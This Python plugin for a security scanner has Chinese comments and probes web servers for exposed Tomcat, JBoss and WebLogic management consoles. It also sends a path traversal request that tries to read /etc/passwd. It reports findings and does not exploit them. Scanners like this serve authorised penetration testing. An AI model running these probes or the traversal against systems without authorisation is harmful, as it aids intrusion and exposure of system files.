"""
中间件漏洞检测插件 - Tomcat / JBoss / WebLogic / Jetty / Nginx
来源: E:\tools\03-漏洞利用\中间件\middleware_exp
"""
import urllib.request
import urllib.error
import re
from plugins.base import BasePlugin, CheckResult, VerifyResult


class MiddlewareCheckPlugin(BasePlugin):
    name = "middleware_check"
    description = "中间件管理接口探测（Tomcat/JBoss/WebLogic/Jetty/Nginx）"
    keywords = ["tomcat", "jboss", "weblogic", "nginx", "apache", "jetty", "iis"]
    fingerprints = keywords  # 兼容旧字段
    severity = "high"
    can_exploit = False

    def _req(self, url, timeout=None):
        t = timeout or self.timeout
        headers = {"User-Agent": "Mozilla/5.0"}
        try:
            req = urllib.request.Request(url, headers=headers)
            resp = urllib.request.urlopen(req, timeout=t)
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "ignore")
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers), e.read().decode("utf-8", "ignore")
        except Exception as e:
            return 0, {}, str(e)

    def check(self, target, profile):
        server = profile.server.lower()
        checks = []

        if "tomcat" in server or "apache" in server:
            checks.append("tomcat")
        if "jboss" in server or "weblogic" in server:
            checks.append("jboss")
        if "nginx" in server:
            checks.append("nginx")

        if checks:
            return CheckResult(
                vulnerable=True,
                confidence=0.5,
                reason=f"Server头: {server}，触发检查: {', '.join(checks)}",
                detail=f"协议: {profile.language}",
            )
        return CheckResult(vulnerable=False)

    def verify(self, target, profile):
        base = target.rstrip("/")
        findings = []

        # Tomcat
        for path in ["/manager/html", "/manager/status", "/examples/", "/docs/"]:
            status, headers, body = self._req(base + path)
            if status == 200:
                curl = f"curl -s '{base}{path}'"
                snippet = "".join(body.splitlines()[:3])[:200]
                findings.append(f"Tomcat {path} (HTTP {status}): {snippet[:80]}")
            elif status in (401, 403):
                findings.append(f"Tomcat {path} (HTTP {status}, 需要认证)")

        # JBoss
        for path in ["/jmx-console/", "/web-console/", "/invoker/JMXInvokerServlet"]:
            status, _, body = self._req(base + path)
            if status == 200:
                findings.append(f"JBoss {path} 可访问")

        # WebLogic
        for path in ["/console/", "/wls-wsat/", "/_async/AsyncResponseService"]:
            status, _, body = self._req(base + path)
            if status in (200, 302):
                findings.append(f"WebLogic {path} (HTTP {status})")

        # Nginx 路径穿越
        status, _, body = self._req(base + "/..%2f..%2f..%2fetc/passwd")
        if status == 200:
            findings.append("Nginx 路径穿越: /..%2f..%2f..%2fetc/passwd")

        if findings:
            return VerifyResult(
                vulnerable=True,
                confidence=0.7,
                response="\n".join(findings),
                curl_command=f"curl -s '{base}/manager/html'",
                screenshot_hint="截取每个路径的 curl 命令 + HTTP 状态码",
            )
        return VerifyResult(vulnerable=False)